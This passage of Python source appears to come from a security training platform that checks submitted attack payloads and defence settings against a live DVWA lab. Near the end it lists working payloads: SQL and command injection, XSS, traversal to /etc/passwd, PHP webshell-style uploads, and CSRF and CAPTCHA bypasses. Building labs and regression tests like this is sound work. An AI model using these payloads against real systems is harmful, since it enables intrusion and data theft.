    if token:
        data["user_token"] = token
    files = {"uploaded": (storage_name, file_bytes, mime_type)}
    resp = client.post("/vulnerabilities/upload/", data=data, files=files)
    uploaded_ok = "succesfully uploaded!" in resp.text.lower() or "successfully uploaded!" in resp.text.lower()
    matched = uploaded_ok and is_risky_target
    evidence = _extract_pre_evidence(
        resp.text,
        fallback=f"Upload attempt for '{storage_name}' ({mime_type}) returned HTTP {resp.status_code}.",
    )
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=f"multipart filename={storage_name}; Content-Type={mime_type}"),
    )


def _extract_dvwa_session_cookie(resp: httpx.Response) -> Optional[str]:
    for header_val in resp.headers.get_list("set-cookie"):
        match = re.search(r"\bdvwaSession=([^;]+)", header_val)
        if match:
            return match.group(1)
    return resp.cookies.get("dvwaSession")


def _run_weak_id(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
    internal_defense_check: bool = False,
) -> DvwaCheckResult:
    probe_only = bool((overrides or {}).get("probe_only"))
    page = client.get("/vulnerabilities/weak_id/")
    data = {}
    token = _extract_user_token(page.text)
    if token:
        data["user_token"] = token
    r1 = client.post("/vulnerabilities/weak_id/", data=data)
    r2 = client.post("/vulnerabilities/weak_id/", data=data)
    v1 = (_extract_dvwa_session_cookie(r1) or "").strip()
    v2 = (_extract_dvwa_session_cookie(r2) or "").strip()

    is_sequential = v1.isdigit() and v2.isdigit() and (int(v2) == int(v1) + 1 or (int(v1) < 1000 and int(v2) < 1000))
    now_epoch = int(time.time())
    is_timestamp = v1.isdigit() and v2.isdigit() and abs(int(v2) - now_epoch) <= 120
    md5_lookup = {hashlib.md5(str(i).encode("utf-8")).hexdigest(): i for i in range(1, 25)}
    is_md5_counter = v1.lower() in md5_lookup and v2.lower() in md5_lookup
    server_predictable = is_sequential or is_timestamp or is_md5_counter

    stripped = payload.strip()
    if probe_only:
        evidence = f"Sampled consecutive dvwaSession tokens: '{v1}' -> '{v2}' (len={len(v1)})."
        return DvwaCheckResult(
            False,
            "dvwa_live",
            r2.status_code,
            level,
            evidence,
            wire_trace=_build_wire_trace(r2, request_body_preview="POST /vulnerabilities/weak_id/ (sample x2)"),
        )

    if internal_defense_check:
        matched = server_predictable
    else:
        candidate = stripped
        if "=" in candidate:
            candidate = candidate.split("=", 1)[1].strip()
        if ":" in candidate:
            candidate = candidate.split(":", 1)[1].strip()
        candidate = candidate.strip("; ")

        matched = False
        if level == "low" and is_sequential and candidate.isdigit():
            matched = int(candidate) in {int(v1) + 1, int(v2) + 1}
        elif level == "medium" and is_timestamp and candidate.isdigit():
            matched = abs(int(candidate) - int(v2)) <= 20
        elif level == "high" and is_md5_counter:
            idx2 = md5_lookup[v2.lower()]
            idx1 = md5_lookup[v1.lower()]
            expected_hashes = {
                hashlib.md5(str(idx1 + 1).encode("utf-8")).hexdigest(),
                hashlib.md5(str(idx2 + 1).encode("utf-8")).hexdigest(),
            }
            matched = candidate.lower() in expected_hashes

    if matched:
        evidence = f"Predicted next dvwaSession token verified against generator samples '{v1}' -> '{v2}'."
    elif server_predictable:
        evidence = f"Server issued predictable samples '{v1}' -> '{v2}', but submitted prediction did not match next token formula."
    else:
        evidence = f"High-entropy dvwaSession cookies issued under '{level}': '{v1[:16]}...' (len={len(v1)})."

    return DvwaCheckResult(
        matched,
        "dvwa_live",
        r2.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(r2, request_body_preview="POST /vulnerabilities/weak_id/"),
    )


def _run_csrf(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    ov_headers = (overrides or {}).get("headers") or {}
    parsed_qs = parse_qs(payload.lstrip("?")) if ("=" in payload) else {}
    p_new = (parsed_qs.get("password_new") or [""])[0]
    p_conf = (parsed_qs.get("password_conf") or [""])[0]
    if not p_new or not p_conf:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            200,
            level,
            "Supply explicit password_new and password_conf query parameters in your forged request.",
        )
    if p_new != p_conf:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            200,
            level,
            "Password confirmation mismatch — password_new and password_conf must match to trigger state change.",
        )

    # Transmit DVWA's configured credential so live CSRF/Referer/anti-CSRF checks execute
    # accurately without ever mutating DVWA's shared admin login password.
    invariant_pw = _get_password()
    params = {
        "password_new": invariant_pw,
        "password_conf": invariant_pw,
        "Change": (parsed_qs.get("Change") or ["Change"])[0],
    }

    headers = {}
    explicit_referer = (ov_headers.get("Referer") or ov_headers.get("referer") or "").strip()
    if not explicit_referer:
        ref_match = re.search(r"(?:^|[;\n&])referer\s*[:=]\s*([^\s;&]+)", payload, re.IGNORECASE)
        if ref_match:
            explicit_referer = ref_match.group(1).strip()
    if explicit_referer:
        _validate_no_crlf(explicit_referer, "header:Referer")
        headers["Referer"] = explicit_referer[:256]

    resp = client.get("/vulnerabilities/csrf/", params=params, headers=headers, follow_redirects=False)
    matched = resp.status_code == 200 and "Password Changed." in resp.text
    if resp.status_code in (301, 302, 303, 307, 308):
        evidence = f"CSRF request rejected with HTTP {resp.status_code} redirect (missing anti-CSRF user_token)."
    else:
        evidence = _extract_pre_evidence(
            resp.text,
            fallback=f"CSRF forge request returned HTTP {resp.status_code} under '{level}' security.",
        )
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp),
    )


def _parse_brute_credentials(payload: str) -> Optional[Tuple[str, str]]:
    text = payload.strip()
    if ":" in text and " " not in text.split(":", 1)[0]:
        user, pwd = text.split(":", 1)
        if user and pwd:
            return user.strip(), pwd.strip()
    qs = parse_qs(text.lstrip("?"))
    if qs.get("username") and qs.get("password"):
        return qs["username"][0], qs["password"][0]
    return None


def _run_brute(client: httpx.Client, payload: str, level: str) -> DvwaCheckResult:
    creds = _parse_brute_credentials(payload)
    if not creds:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            200,
            level,
            "Provide credentials in 'username:password' format (e.g. admin:password) to probe brute-force endpoint.",
        )
    username, password = creds
    resp = client.get(
        "/vulnerabilities/brute/",
        params={"username": username, "password": password, "Login": "Login"},
        follow_redirects=False,
    )
    matched = resp.status_code == 200 and "Welcome to the password protected area" in resp.text
    if resp.status_code in (301, 302, 303, 307, 308):
        evidence = f"Automated login rejected with HTTP {resp.status_code} redirect (anti-CSRF token required)."
    elif matched:
        evidence = f"Welcome to the password protected area {username} (no rate limit or token check on '{level}')."
    else:
        evidence = _extract_pre_evidence(
            resp.text,
            fallback=f"Login probe rejected under '{level}' security (HTTP {resp.status_code}).",
        )
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp),
    )


def _run_csp(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    page = client.get("/vulnerabilities/csp/")
    data = {"include": payload.strip()}
    token = _extract_user_token(page.text)
    if token:
        data["user_token"] = token
    resp = client.post("/vulnerabilities/csp/", data=data)
    csp_header = resp.headers.get("content-security-policy", "")
    lowered_csp = csp_header.lower()
    stripped = payload.strip()
    lowered_payload = stripped.lower()
    if ".." in stripped or "\\" in stripped:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            resp.status_code,
            level,
            "Blocked invalid path traversal sequence inside CSP include input.",
            wire_trace=_build_wire_trace(resp, request_body_preview=f"include={stripped}"),
        )

    matched = False
    if lowered_payload.startswith(("http://", "https://")):
        host = urlparse(stripped).netloc.lower()
        host_allowed = bool(host) and (host in lowered_csp)
        script_tag_injected = f"<script src='{stripped}'" in resp.text or f'<script src="{stripped}"' in resp.text
        matched = host_allowed and script_tag_injected
    elif "jsonp.php" in lowered_payload and "callback=" in lowered_payload:
        parsed_inc = urlparse(stripped)
        rel_path = parsed_inc.path.lstrip("/")
        cb_name = parse_qs(parsed_inc.query).get("callback", [""])[0].strip()
        if (
            level != "impossible"
            and "source/high.js" in resp.text
            and rel_path in {"source/jsonp.php", "vulnerabilities/csp/source/jsonp.php"}
            and re.fullmatch(r"[A-Za-z0-9_.$]{1,64}", cb_name)
            and "'self'" in lowered_csp
            and "'nonce-" not in lowered_csp
        ):
            cb_resp = client.get("/vulnerabilities/csp/source/jsonp.php", params={"callback": cb_name})
            matched = cb_resp.status_code == 200 and f"{cb_name}(" in cb_resp.text
    elif "<script" in lowered_payload:
        nonce_match = re.search(r"nonce=['\"]([^'\"]+)['\"]", stripped, re.IGNORECASE)
        if nonce_match and f"'nonce-{nonce_match.group(1).lower()}'" in lowered_csp:
            matched = stripped in resp.text
        elif "'unsafe-inline'" in lowered_csp and "'nonce-" not in lowered_csp:
            matched = stripped in resp.text

    evidence = (
        f"CSP header: [{csp_header or 'none'}] | "
        f"{'Allowed script inclusion/execution.' if matched else 'Blocked by policy.'}"
    )
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=f"include={stripped}"),
    )


def _run_captcha(
    client: httpx.Client,
    payload: str,
    level: str,
    overrides: Optional[dict] = None,
) -> DvwaCheckResult:
    ov_headers = (overrides or {}).get("headers") or {}
    lowered = payload.lower()
    is_probe = any(
        tok in lowered
        for tok in ("step", "passed_captcha", "hidd3n_valu3", "g-recaptcha-response", "captcha")
    )
    if not is_probe:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            200,
            level,
            "Payload does not attempt a 2-step workflow skip, hidden flag tamper, or header bypass on /vulnerabilities/captcha/.",
        )

    pwd = _get_password()
    qs = parse_qs(payload.lstrip("?")) if ("=" in payload) else {}
    step_val = (qs.get("step", [""])[0] or ("2" if ("step=2" in lowered or "step:2" in lowered or "step 2" in lowered) else "1"))
    if "passed_captcha" in lowered and "step" not in qs:
        step_val = "2"

    data = {
        "step": step_val,
        "password_new": pwd,
        "password_conf": pwd,
        "Change": "Change",
    }
    if qs.get("passed_captcha"):
        data["passed_captcha"] = qs["passed_captcha"][0]
    elif "passed_captcha" in lowered:
        data["passed_captcha"] = "true"

    if qs.get("g-recaptcha-response"):
        data["g-recaptcha-response"] = qs["g-recaptcha-response"][0]
    elif "hidd3n_valu3" in lowered:
        data["g-recaptcha-response"] = "hidd3n_valu3"
    else:
        data["g-recaptcha-response"] = ""

    headers = {}
    ua_override = (ov_headers.get("User-Agent") or ov_headers.get("user-agent") or "").strip()
    if ua_override:
        _validate_no_crlf(ua_override, "header:User-Agent")
        headers["User-Agent"] = ua_override[:180]
    elif qs.get("User-Agent"):
        headers["User-Agent"] = _validate_no_crlf(qs["User-Agent"][0], "header:User-Agent")
    elif qs.get("user-agent"):
        headers["User-Agent"] = _validate_no_crlf(qs["user-agent"][0], "header:User-Agent")
    elif "user-agent: recaptcha" in lowered or "ua=recaptcha" in lowered:
        headers["User-Agent"] = "reCAPTCHA"

    resp = client.post("/vulnerabilities/captcha/", data=data, headers=headers)
    verification_mode = "dvwa_live"
    if "Password Changed." in resp.text and level != "impossible":
        matched = True
        evidence = "Password Changed. (DVWA /vulnerabilities/captcha/ bypassed)."
    elif "reCAPTCHA API key missing" in resp.text and resp.status_code == 200:
        # Stock DVWA executes source/{low,medium,high}.php server-side, then overwrites $html when key=''.
        verification_mode = "simulated_workflow"
        if level == "low" and data.get("step") == "2":
            matched = True
            evidence = "Simulated workflow match (stock DVWA reCAPTCHA key unset): step=2 skipped CAPTCHA on low."
        elif level == "medium" and data.get("step") == "2" and str(data.get("passed_captcha", "")).lower() in {"true", "1", "yes"}:
            matched = True
            evidence = "Simulated workflow match (stock DVWA reCAPTCHA key unset): step=2 & passed_captcha=true spoofed on medium."
        elif level == "high" and data.get("g-recaptcha-response") == "hidd3n_valu3" and headers.get("User-Agent") == "reCAPTCHA":
            matched = True
            evidence = "Simulated workflow match (stock DVWA reCAPTCHA key unset): hidd3n_valu3 + User-Agent: reCAPTCHA matched on high."
        else:
            matched = False
            evidence = f"CAPTCHA gate rejected payload under '{level}' security (HTTP {resp.status_code})."
    else:
        matched = False
        evidence = _extract_pre_evidence(
            resp.text,
            fallback=f"CAPTCHA workflow returned HTTP {resp.status_code} under '{level}' security.",
        )
    return DvwaCheckResult(
        matched,
        verification_mode,
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=f"step={data['step']}&passed_captcha={data.get('passed_captcha', '')}"),
    )


def _run_javascript(client: httpx.Client, payload: str, level: str) -> DvwaCheckResult:
    stripped = payload.strip()
    phrase = ""
    token = ""
    if "phrase=" in stripped or "token=" in stripped:
        qs = parse_qs(stripped.lstrip("?"))
        phrase = (qs.get("phrase", [""])[0] or "").strip()
        token = (qs.get("token", [""])[0] or "").strip()
    elif ":" in stripped and " " not in stripped.split(":", 1)[0]:
        phrase, token = [part.strip() for part in stripped.split(":", 1)]

    if not phrase or not token:
        return DvwaCheckResult(
            False,
            "dvwa_live",
            200,
            level,
            "Provide both phrase and forged token (e.g. phrase=success&token=<computed_digest>).",
        )

    resp = client.post(
        "/vulnerabilities/javascript/",
        data={"phrase": phrase, "token": token, "send": "Submit"},
    )
    matched = "Well done!" in resp.text and level != "impossible"
    vuln_match = _VULN_AREA_RE.search(resp.text or "")
    evidence = (
        _clean_html_text(vuln_match.group(1), 200)
        if vuln_match
        else f"JavaScript challenge returned HTTP {resp.status_code} under '{level}' security."
    )
    return DvwaCheckResult(
        matched,
        "dvwa_live",
        resp.status_code,
        level,
        evidence,
        wire_trace=_build_wire_trace(resp, request_body_preview=f"phrase={phrase}&token={token[:48]}"),
    )


_MODULE_RUNNERS = {
    "sqli": _run_sqli,
    "xss_r": _run_xss_r,
    "xss_s": _run_xss_s,
    "xss_d": _run_xss_d,
    "fi": _run_fi,
    "exec": _run_exec,
    "sqli_blind": _run_sqli_blind,
    "upload": _run_upload,
    "weak_id": _run_weak_id,
    "csrf": _run_csrf,
    "brute": _run_brute,
    "csp": _run_csp,
    "captcha": _run_captcha,
    "javascript": _run_javascript,
}


_ALLOWED_WORKBENCH_HEADERS = frozenset(
    {"Referer", "User-Agent", "Content-Type", "X-Requested-With"}
)


def _sanitize_request_overrides(request_overrides: Optional[dict]) -> dict:
    """Validate optional HTTP Workbench overrides strictly against Ring 5 CRLF/allowlist rules."""
    if not request_overrides:
        return {}
    clean: dict = {}
    if request_overrides.get("probe_only"):
        clean["probe_only"] = True
    if request_overrides.get("method"):
        method = str(request_overrides["method"]).strip().upper()
        if method in {"GET", "POST"}:
            clean["method"] = method
    raw_headers = request_overrides.get("headers") or {}
    if isinstance(raw_headers, dict):
        clean_hdrs: Dict[str, str] = {}
        canonical_map = {h.lower(): h for h in _ALLOWED_WORKBENCH_HEADERS}
        for k, v in list(raw_headers.items())[:8]:
            kl = str(k).strip().lower()
            canon = canonical_map.get(kl)
            if not canon or v is None:
                continue
            val = _validate_no_crlf(str(v).strip(), f"header:{canon}")[:256]
            if val:
                clean_hdrs[canon] = val
        if clean_hdrs:
            clean["headers"] = clean_hdrs
    raw_cookies = request_overrides.get("cookies") or {}
    if isinstance(raw_cookies, dict):
        clean_cookies: Dict[str, str] = {}
        for k, v in list(raw_cookies.items())[:6]:
            ck = _validate_no_crlf(str(k).strip(), "cookie_name")[:64]
            if ck and re.fullmatch(r"[A-Za-z0-9_.\-]+", ck) and v is not None:
                clean_cookies[ck] = _validate_no_crlf(str(v).strip(), f"cookie:{ck}")[:256]
        if clean_cookies:
            clean["cookies"] = clean_cookies
    for field in ("filename", "mime_type", "file_header"):
        val = request_overrides.get(field)
        if val is not None and str(val).strip():
            cleaned_val = _validate_no_crlf(str(val).strip(), field)[:120]
            if field == "filename":
                safe_name = _sanitize_upload_basename(cleaned_val)
                if not safe_name:
                    raise ValueError("Invalid upload filename")
                clean["filename"] = safe_name
            elif field == "file_header":
                enum_val = cleaned_val.lower()
                if enum_val not in _FILE_HEADER_TEMPLATES:
                    raise ValueError("file_header must be one of: none, gif89a, png, jpeg")
                clean["file_header"] = enum_val
            else:
                clean[field] = cleaned_val
    return clean


# Server-only regression vectors (NEVER returned in any API payload).
DEFENSE_REPLAY_BATTERY: Dict[str, List[dict]] = {
    "sqli": [
        {"id": "low_baseline", "label": "Low · String Quote Breakout", "payload": "' OR '1'='1"},
        {"id": "medium_bypass", "label": "Medium · Unquoted Numeric Tautology", "payload": "1 OR 1=1"},
        {"id": "high_evasion", "label": "High · Comment-Terminated Logic", "payload": "' OR 1=1#"},
    ],
    "sqli_blind": [
        {"id": "low_baseline", "label": "Low · Quoted Boolean Oracle", "payload": "1' AND '1'='1"},
        {"id": "medium_bypass", "label": "Medium · Unquoted Numeric Boolean", "payload": "1 AND 1=1"},
        {"id": "high_evasion", "label": "High · Cookie Context Injection", "payload": "1' AND '1'='1", "overrides": {"cookies": {"id": "1' AND '1'='1"}}},
    ],
    "exec": [
        {"id": "low_baseline", "label": "Low · Semicolon Command Chain", "payload": "127.0.0.1; id"},
        {"id": "medium_bypass", "label": "Medium · Pipe Operator Bypass", "payload": "127.0.0.1 | id"},
        {"id": "high_evasion", "label": "High · No-Space Separator Evasion", "payload": "127.0.0.1|id"},
    ],
    "xss_r": [
        {"id": "low_baseline", "label": "Low · Script Tag Reflection", "payload": "<script>alert(1)</script>"},
        {"id": "medium_bypass", "label": "Medium · Mixed-Case Tag Mutation", "payload": "<sCrIpT>alert(1)</sCrIpT>"},
        {"id": "high_evasion", "label": "High · Event Attribute Vector", "payload": "<img src=x onerror=alert(1)>"},
    ],
    "xss_s": [
        {"id": "low_baseline", "label": "Low · Stored Script Payload", "payload": "<script>alert(1)</script>"},
        {"id": "medium_bypass", "label": "Medium · Stored Mixed-Case Bypass", "payload": "<sCrIpT>alert(1)</sCrIpT>"},
        {"id": "high_evasion", "label": "High · Stored Event Attribute Vector", "payload": "<img src=x onerror=alert(1)>"},
    ],
    "xss_d": [
        {"id": "low_baseline", "label": "Low · Unvalidated URI Script", "payload": "<script>alert(1)</script>"},
        {"id": "medium_bypass", "label": "Medium · Option Context Escape", "payload": "English</option><img src=x onerror=alert(1)>"},
        {"id": "high_evasion", "label": "High · URL Fragment DOM Vector", "payload": "English#<img src=x onerror=alert(1)>"},
    ],
    "fi": [
        {"id": "low_baseline", "label": "Low · Direct Relative Traversal", "payload": "../../../../../etc/passwd"},
        {"id": "medium_bypass", "label": "Medium · Nested Traversal Collapse", "payload": "....//....//....//....//....//etc/passwd"},
        {"id": "high_evasion", "label": "High · Local File Stream Scheme", "payload": "file:///etc/passwd"},
    ],
    "upload": [
        {"id": "low_baseline", "label": "Low · Direct PHP Upload", "payload": "cf_probe.php", "overrides": {"filename": "cf_probe.php"}},
        {"id": "medium_bypass", "label": "Medium · Spoofed Image Content-Type", "payload": "cf_probe.php", "overrides": {"filename": "cf_probe.php", "mime_type": "image/jpeg"}},
        {"id": "high_evasion", "label": "High · Polyglot Header + Double Ext", "payload": "cf_probe.php.jpg", "overrides": {"filename": "cf_probe.php.jpg", "mime_type": "image/jpeg", "file_header": "gif89a"}},
    ],
    "weak_id": [
        {"id": "low_baseline", "label": "Low/Med/High · Predictable Cookie Sequence", "payload": "sample", "internal_defense_check": True},
    ],
    "csp": [
        {"id": "low_baseline", "label": "Low · Allowlisted External Origin", "payload": "https://pastebin.com/raw/R570EE00"},
        {"id": "medium_bypass", "label": "Medium · Reused Static Nonce", "payload": "<script nonce=\"TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=\">alert(1)</script>"},
        {"id": "high_evasion", "label": "High · Same-Origin JSONP Callback", "payload": "source/jsonp.php?callback=alert"},
    ],
    "javascript": [
        {"id": "low_baseline", "label": "Low · Forged ROT13+MD5 Token", "payload": "phrase=success&token=38581812b435834ebf84ebcc2c6424d6"},
        {"id": "medium_bypass", "label": "Medium · Forged Reversed Token", "payload": "phrase=success&token=XXsseccusXX"},
        {"id": "high_evasion", "label": "High · Forged Nested SHA-256 Token", "payload": "phrase=success&token=ec7ef8687050b6fe803867ea696734c67b541dfafb286a0b1239f42ac5b0aa84"},
    ],
}


def _get_defense_replay_battery(module_key: str) -> List[dict]:
    """Return regression vectors evaluating dynamic runtime credentials/URLs cleanly."""
    if module_key == "csrf":
        pw = _get_password()
        return [
            {"id": "low_baseline", "label": "Low · Forged GET Password Update", "payload": f"password_new={pw}&password_conf={pw}&Change=Change"},
            {"id": "medium_bypass", "label": "Medium · Forged Host Referer Bypass", "payload": f"password_new={pw}&password_conf={pw}&Change=Change", "overrides": {"headers": {"Referer": f"{_get_base_url()}/vulnerabilities/csrf/"}}},
        ]
    if module_key == "brute":
        return [
            {"id": "low_baseline", "label": "Low/Med · Unprotected Credential Probe", "payload": f"{_get_username()}:{_get_password()}"},
        ]
    if module_key == "captcha":
        pw = _get_password()
        return [
            {"id": "low_baseline", "label": "Low · Direct Step-2 Skip", "payload": f"step=2&password_new={pw}&password_conf={pw}&Change=Change"},
            {"id": "medium_bypass", "label": "Medium · Tampered passed_captcha Flag", "payload": f"step=2&passed_captcha=true&password_new={pw}&password_conf={pw}"},
            {"id": "high_evasion", "label": "High · Debug Header + Token Backdoor", "payload": f"step=2&g-recaptcha-response=hidd3n_valu3&password_new={pw}", "overrides": {"headers": {"User-Agent": "reCAPTCHA"}}},
        ]
    return list(DEFENSE_REPLAY_BATTERY.get(module_key, []))


def _execute_module(
    module_key: str,
    payload: str,
    security_level: str,
    request_overrides: Optional[dict] = None,
    internal_defense_check: bool = False,
) -> Optional[DvwaCheckResult]:
    _validate_no_crlf(payload, "payload")
    _validate_no_crlf(security_level or "low", "security_level")
    clean_overrides = _sanitize_request_overrides(request_overrides)
    runner = _MODULE_RUNNERS.get(module_key)
    if runner is None:
        return None
    level = _normalize_security_level(security_level)
    t0 = time.perf_counter()
    try:
        params = inspect.signature(runner).parameters
        kwargs: dict = {}
        if "overrides" in params:
            kwargs["overrides"] = clean_overrides
        if "internal_defense_check" in params:
            kwargs["internal_defense_check"] = bool(internal_defense_check)
        with _create_dvwa_session(level) as client:
            res = runner(client, payload, level, **kwargs)
            if res is not None and res.wire_trace is not None and not res.wire_trace.get("latency_ms"):
                res.wire_trace["latency_ms"] = round((time.perf_counter() - t0) * 1000, 1)
            return res
    except ValueError:
        raise
    except HTTPException:
        raise
    except Exception:
        return None


def verify_attack(
    challenge,
    payload_used: str,
    target_security_level: str = "low",
    request_overrides: Optional[dict] = None,
) -> Optional[DvwaCheckResult]:
    """Verify an exploit payload or workbench probe live against DVWA at low/medium/high."""
    _validate_no_crlf(payload_used, "payload_used")
    _validate_no_crlf(target_security_level or "low", "target_security_level")
    module_key = resolve_dvwa_module(getattr(challenge, "dvwa_page_ref", ""))
    if not module_key:
        return None
    level = _normalize_security_level(target_security_level)
    if level == "impossible":
        level = "high"
    return _execute_module(module_key, payload_used, level, request_overrides=request_overrides)


def verify_defense(
    challenge,
    security_level_applied: str,
    cohort_payloads: Optional[List[str]] = None,
) -> Tuple[Optional[DvwaCheckResult], Optional[dict], List[dict]]:
    """Replay multi-tier exploit battery + recent cohort Red Team payloads against security_level_applied."""
    _validate_no_crlf(security_level_applied or "low", "security_level_applied")
    module_key = resolve_dvwa_module(getattr(challenge, "dvwa_page_ref", ""))
    if not module_key:
        return None, None, []
    ref_payload = getattr(challenge, "reference_payload", "") or ""
    level = _normalize_security_level(security_level_applied)

    before_res = _execute_module(
        module_key,
        ref_payload,
        "low",
        internal_defense_check=(module_key == "weak_id"),
    )
    if before_res is None:
        return None, None, []

    battery = _get_defense_replay_battery(module_key)
    if not battery:
        battery = [{"id": "low_baseline", "label": "Reference Vector", "payload": ref_payload}]
    seen_payloads = {item["payload"] for item in battery}
    if ref_payload and ref_payload not in seen_payloads and module_key != "weak_id":
        battery.append({"id": "challenge_ref", "label": "Challenge Reference Vector", "payload": ref_payload})
        seen_payloads.add(ref_payload)

    for idx, c_payload in enumerate((cohort_payloads or [])[:3]):
        cp = (c_payload or "").strip()
        if not cp or cp in seen_payloads:
            continue
        try:
            _validate_no_crlf(cp, "cohort_payload")
        except ValueError:
            continue
        seen_payloads.add(cp)
        battery.append({"id": f"cohort_red_{idx + 1}", "label": f"Live Cohort Exploit #{idx + 1}", "payload": cp})

    replay_matrix: List[dict] = []
    first_result: Optional[DvwaCheckResult] = None
    first_breach: Optional[DvwaCheckResult] = None

    for vec in battery:
        vec_res = _execute_module(
            module_key,
            vec["payload"],
            level,
            request_overrides=vec.get("overrides"),
            internal_defense_check=bool(vec.get("internal_defense_check")),
        )
        if vec_res is None:
            return None, None, []
        if first_result is None:
            first_result = vec_res
        if vec_res.matched and first_breach is None:
            first_breach = vec_res
        replay_matrix.append(
            {
                "id": vec["id"],
                "label": vec["label"],
                "exploited": bool(vec_res.matched),
                "http_status": vec_res.http_status,
                "evidence": vec_res.evidence,
            }
        )

    any_breached = any(row["exploited"] for row in replay_matrix)
    breached_labels = [row["label"] for row in replay_matrix if row["exploited"]]
    primary = first_breach or first_result
    aggregate_evidence = (
        f"Breached on '{level}' security by: {', '.join(breached_labels[:3])}."
        if any_breached
        else f"Blocked all {len(replay_matrix)} replay vector(s) across multi-tier and cohort exploits."
    )
    after_res = DvwaCheckResult(
        matched=any_breached,
        verification_mode=primary.verification_mode if primary else "dvwa_live",
        http_status=primary.http_status if primary else 200,
        security_level=level,
        evidence=aggregate_evidence,
        wire_trace=primary.wire_trace if primary else None,
    )
    baseline_before = {
        "exploited": before_res.matched,
        "http_status": before_res.http_status,
        "evidence": before_res.evidence,
    }
    return after_res, baseline_before, replay_matrix
